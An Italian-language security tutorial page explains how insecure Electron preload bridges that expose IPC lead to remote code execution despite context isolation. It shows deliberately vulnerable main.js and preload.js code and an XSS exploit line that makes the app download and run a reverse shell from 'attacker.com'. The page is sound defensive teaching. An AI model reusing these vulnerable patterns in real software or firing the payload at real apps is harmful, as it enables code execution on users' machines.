# <span class="translation-source-anchor" id="electron-contextisolation-rce-via-ipc"></span>RCE in Electron tramite IPC con isolamento del contesto

{{#include ../../banners/hacktricks-training.md}}

L'isolamento del contesto non rende sicuro un bridge preload non sicuro. Se un preload espone l'IPC privilegiato ai contenuti del renderer, un attacco XSS o un renderer compromesso può chiamare quel bridge; l'RCE dipende quindi dalla convalida e dalle funzionalità del relativo gestore nel processo principale. Electron consiglia di esporre un solo metodo circoscritto per operazione, convalidare i mittenti IPC e non esporre mai le primitive IPC grezze.<sup>[[3]](#references)[[4]](#references)</sup>

**La maggior parte di questi esempi è tratta da qui** [**https://www.youtube.com/watch?v=xILfQGkLXQo**](https://www.youtube.com/watch?v=xILfQGkLXQo). Guarda il video per ulteriori informazioni.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="example-0"></span>Esempio 0

Esempio da [https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own?slide=21) (nelle slide è disponibile l'esempio completo di come MS Teams abbia sfruttato una XSS per ottenere RCE; questo è solo un esempio molto semplice):<sup>[[2]](#references)</sup>

<figure><img src="../../images/image (9) (1) (1) (1) (1).png" alt=""><figcaption></figcaption></figure>

## <span class="translation-source-anchor" id="example-1"></span>Esempio 1

Controlla come `main.js` ascolta `getUpdate` e **scarica ed esegue qualsiasi URL** ricevuto.\
Controlla anche come `preload.js` **espone qualsiasi evento IPC** del processo principale.

```javascript
// Part of code of main.js
ipcMain.on("getUpdate", (event, url) => {
  console.log("getUpdate: " + url)
  mainWindow.webContents.downloadURL(url)
  mainWindow.download_url = url
})

mainWindow.webContents.session.on(
  "will-download",
  (event, item, webContents) => {
    console.log("downloads path=" + app.getPath("downloads"))
    console.log("mainWindow.download_url=" + mainWindow.download_url)
    url_parts = mainWindow.download_url.split("/")
    filename = url_parts[url_parts.length - 1]
    mainWindow.downloadPath = app.getPath("downloads") + "/" + filename
    console.log("downloadPath=" + mainWindow.downloadPath)
    // Set the save path, making Electron not to prompt a save dialog.
    item.setSavePath(mainWindow.downloadPath)

    item.on("updated", (event, state) => {
      if (state === "interrupted") {
        console.log("Download is interrupted but can be resumed")
      } else if (state === "progressing") {
        if (item.isPaused()) console.log("Download is paused")
        else console.log(`Received bytes: ${item.getReceivedBytes()}`)
      }
    })

    item.once("done", (event, state) => {
      if (state === "completed") {
        console.log("Download successful, running update")
        fs.chmodSync(mainWindow.downloadPath, 0755)
        var child = require("child_process").execFile
        child(mainWindow.downloadPath, function (err, data) {
          if (err) {
            console.error(err)
            return
          }
          console.log(data.toString())
        })
      } else console.log(`Download failed: ${state}`)
    })
  }
)
```

```javascript
// Part of code of preload.js
window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```

Exploit:

```html
<script>
  electronSend("getUpdate", "https://attacker.com/path/to/revshell.sh")
</script>
```

## <span class="translation-source-anchor" id="example-2"></span>Esempio 2

Se il preload espone `shell.openExternal` senza convalidare lo schema e la destinazione, un input controllato dal renderer può avviare gestori esterni registrati. La possibilità che ciò porti all'esecuzione di codice dipende dalla piattaforma, dai gestori installati, dallo schema e dalla versione di Electron; limita l'accesso a una lista esplicita di destinazioni `https:` previste.<sup>[[3]](#references)</sup>

```javascript
// Part of preload.js code
window.electronOpenInBrowser = (url) => {
  shell.openExternal(url)
}
```

## <span class="translation-source-anchor" id="example-3"></span>Esempio 3

Se il preload espone una comunicazione senza restrizioni con il processo principale, un attacco XSS può inviare nomi di canale e dati arbitrari. L'impatto dipende dai gestori IPC registrati e dai relativi controlli di autorizzazione.

```javascript
window.electronListen = (event, cb) => {
  ipcRenderer.on(event, cb)
}

window.electronSend = (event, data) => {
  ipcRenderer.send(event, data)
}
```


## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [Workshop: hacking di app desktop moderne tramite XSS e RCE](https://www.youtube.com/watch?v=xILfQGkLXQo)
- [2] [Come ho hackerato Microsoft Teams e ottenuto 150.000 $ in Pwn2Own](https://speakerdeck.com/masatokinugawa/how-i-hacked-microsoft-teams-and-got-150000-dollars-in-pwn2own)
- [3] [Electron — Checklist di sicurezza](https://www.electronjs.org/docs/latest/tutorial/security)
- [4] [Electron — Isolamento del contesto ed esposizione sicura delle API](https://www.electronjs.org/docs/latest/tutorial/context-isolation)

{{#include ../../banners/hacktricks-training.md}}
